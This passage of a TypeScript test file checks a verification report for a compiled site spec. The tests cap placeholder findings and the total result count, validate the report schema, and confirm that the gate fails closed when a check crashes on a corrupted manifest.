    spec = build(spec, ops);
    const report = check(compile(spec));
    expect(VerificationReportSchema.safeParse(report).success).toBe(true);
    const placeholders = report.results.filter((result) => result.id === "content.placeholders");
    expect(placeholders.length).toBeLessThanOrEqual(12);
    expect(placeholders.at(-1)?.title).toMatch(/more like this/);
    expect(report.results.length).toBeLessThanOrEqual(400);
  });

  it("fails closed when a check crashes", () => {
    const compiled = landing();
    const broken = {
      ...compiled,
      manifest: { ...compiled.manifest, pages: null as unknown as Compiled["manifest"]["pages"] },
    };
    const report = check(broken);
    expect(report.gate).toBe("fail");
    expect(VerificationReportSchema.safeParse(report).success).toBe(true);
  });
});
